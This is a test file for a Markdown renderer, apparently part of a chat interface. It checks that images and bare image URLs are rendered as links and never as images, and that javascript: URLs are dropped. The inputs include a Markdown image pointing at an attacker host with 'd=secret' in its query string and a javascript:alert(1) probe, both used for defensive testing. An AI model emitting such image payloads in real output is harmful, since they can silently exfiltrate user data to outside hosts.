import { describe, it, expect } from 'vitest';
import { render } from '@testing-library/react';
import { renderMarkdown } from './markdown';

const html = (text: string) => render(<div>{renderMarkdown(text)}</div>).container;

/**
 * THE FRAME LOADS NO IMAGE FROM A MESSAGE'S TEXT. A Markdown image or a bare image URL, whoever wrote it, is a link
 * the visitor may open, so a reply cannot make the frame fetch from another host on render (no tracking pixel, no
 * zero-click exfiltration through a query string).
 */
describe('renderMarkdown loads no image', () => {
  it('a Markdown image is a link labeled with its alt text', () => {
    const c = html('Here: ![chart](https://attacker.s3.amazonaws.com/p.png?d=secret)');
    expect(c.querySelector('img')).toBeNull();
    const a = c.querySelector('a');
    expect(a?.getAttribute('href')).toBe('https://attacker.s3.amazonaws.com/p.png?d=secret');
    expect(a?.textContent).toBe('chart');
    expect(a?.getAttribute('rel')).toContain('noopener');
    expect(c.textContent).not.toContain('!');
  });

  it('a Markdown image with no alt text is labeled with its URL', () => {
    const c = html('![](https://example.com/x.png)');
    expect(c.querySelector('img')).toBeNull();
    expect(c.querySelector('a')?.textContent).toBe('https://example.com/x.png');
  });

  it('a bare image URL is a link, not an image', () => {
    const c = html('see https://example.com/pixel.gif?u=1');
    expect(c.querySelector('img')).toBeNull();
    expect(c.querySelector('a')?.getAttribute('href')).toBe('https://example.com/pixel.gif?u=1');
  });

  it('a Markdown image with an unsafe URL shows its label alone', () => {
    const c = html('![x](javascript:alert(1))');
    expect(c.querySelector('img')).toBeNull();
    expect(c.querySelector('a')).toBeNull();
  });
});
